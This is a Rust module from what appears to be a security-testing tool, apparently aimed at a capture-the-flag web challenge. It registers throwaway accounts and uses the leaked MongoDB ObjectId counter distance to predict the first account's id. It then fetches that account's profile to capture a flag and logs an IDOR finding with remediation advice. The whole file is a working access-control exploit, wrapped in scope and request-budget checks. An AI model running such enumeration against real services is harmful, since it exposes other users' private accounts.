//! MongoDB ObjectId "first document" recovery.
//!
//! The registration response leaks its own ObjectId and the counter distance
//! to the first document. The counter is the last six hex characters of the
//! ObjectId, so the first document id is derived without guessing.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum ObjectIdError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct ObjectIdInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct ObjectIdSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

pub async fn run(input: ObjectIdInput) -> Result<ObjectIdSummary, ObjectIdError> {
    let target = Url::parse(&input.target)
        .map_err(|error| ObjectIdError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    origin.set_fragment(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(15))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| ObjectIdError::Setup(error.to_string()))?;

    let mut summary = ObjectIdSummary::default();
    let start_timestamp = match client.get(format!("{origin}/starttime")).send().await {
        Ok(response) => response
            .text()
            .await
            .ok()
            .and_then(|text| text.trim().parse::<u64>().ok()),
        Err(_) => None,
    };
    for attempt in 0..3 {
        if summary.attempted >= input.max_requests {
            break;
        }
        let Ok(register) = Url::parse(&format!("{origin}/register")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &register).await? {
            return Ok(summary);
        }
        let username = format!("dh{}", uuid::Uuid::new_v4().simple());
        summary.attempted += 1;
        let response = match client
            .post(register.clone())
            .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
            .body(format!("username={username}&password=Password123!"))
            .send()
            .await
        {
            Ok(response) => response,
            Err(error) => {
                summary.notes.push(format!(
                    "register attempt {attempt}: {register}: {error}"
                ));
                continue;
            }
        };
        let status = response.status().as_u16();
        let text = response.text().await.unwrap_or_default();
        let Ok(body) = serde_json::from_str::<Value>(&text) else {
            summary.notes.push(format!(
                "register attempt {attempt}: status {status}: {}",
                text.chars().take(120).collect::<String>()
            ));
            continue;
        };
        let Some(user_id) = body.get("userId").and_then(|value| value.as_str()) else {
            summary.notes.push(format!(
                "register attempt {attempt}: no userId in {}",
                text.chars().take(120).collect::<String>()
            ));
            continue;
        };
        let distance = body
            .get("distance")
            .and_then(|value| value.as_i64())
            .or_else(|| {
                body.get("distance")
                    .and_then(|value| value.as_str())
                    .and_then(|value| value.parse::<i64>().ok())
            })
            .or_else(|| {
                body.get("maybehint")
                    .and_then(|value| value.as_str())
                    .and_then(|text| {
                        text.split_whitespace()
                            .find_map(|word| word.parse::<i64>().ok())
                    })
            })
            .unwrap_or(0);
        let candidates = first_object_ids(user_id, distance, start_timestamp);
        if candidates.is_empty() {
            summary.notes.push(format!(
                "no object id candidates for user {user_id} distance {distance}"
            ));
            continue;
        }
        let mut paths: Vec<String> = Vec::new();
        for candidate in &candidates {
            paths.push(format!("/profile/{candidate}"));
            paths.push(format!("/user/{candidate}"));
            paths.push(format!("/users/{candidate}"));
        }
        paths.push(format!("/profile/{user_id}"));
        for path in paths {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let Ok(response) = client.get(url.clone()).send().await else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding = create_finding(&input, &url, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    summary
        .notes
        .push("ObjectId counter recovery did not reach the first document".to_string());
    Ok(summary)
}

fn first_object_ids(user_id: &str, distance: i64, start_timestamp: Option<u64>) -> Vec<String> {
    if user_id.len() != 24 || !user_id.chars().all(|character| character.is_ascii_hexdigit()) {
        return Vec::new();
    }
    let machine = &user_id[8..18];
    let Ok(counter) = u32::from_str_radix(&user_id[18..24], 16) else {
        return Vec::new();
    };
    let mut first_counter = counter as i64 - distance;
    if !(0..=0xFF_FFFF).contains(&first_counter) {
        return Vec::new();
    }
    let mut prefixes: Vec<u32> = Vec::new();
    if let Some(timestamp) = start_timestamp {
        if timestamp <= u32::MAX as u64 {
            prefixes.push(timestamp as u32);
            prefixes.push((timestamp as u32).saturating_sub(1));
            prefixes.push((timestamp as u32).saturating_add(1));
        }
    }
    if let Ok(own) = u32::from_str_radix(&user_id[..8], 16) {
        prefixes.push(own);
    }
    let mut ids = Vec::new();
    for prefix in prefixes {
        ids.push(format!("{prefix:08x}{machine}{first_counter:06x}"));
        first_counter += 1;
        ids.push(format!("{prefix:08x}{machine}{first_counter:06x}"));
        first_counter -= 2;
        ids.push(format!("{prefix:08x}{machine}{first_counter:06x}"));
        first_counter += 1;
    }
    ids.sort();
    ids.dedup();
    ids
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, ObjectIdError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &ObjectIdInput,
    url: &Url,
    flag: &str,
) -> Result<FindingId, ObjectIdError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| ObjectIdError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("predictable ObjectId exposes the first account on {}", url.path()),
        class: VulnClass::Idor,
        cwe: Some("CWE-639".to_string()),
        endpoint_id: None,
        param: Some("id".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "The registration response disclosed the ObjectId counter distance, allowing direct access to the first (privileged) account and its flag."
                .to_string(),
        ),
        remediation: Some(
            "Authorize object reads by owner and do not expose internal identifier structure."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "objectid-first".to_string(),
        validated_by: Some("objectid-first".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("objectid-first-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "objectid-first"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "objectid-first",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
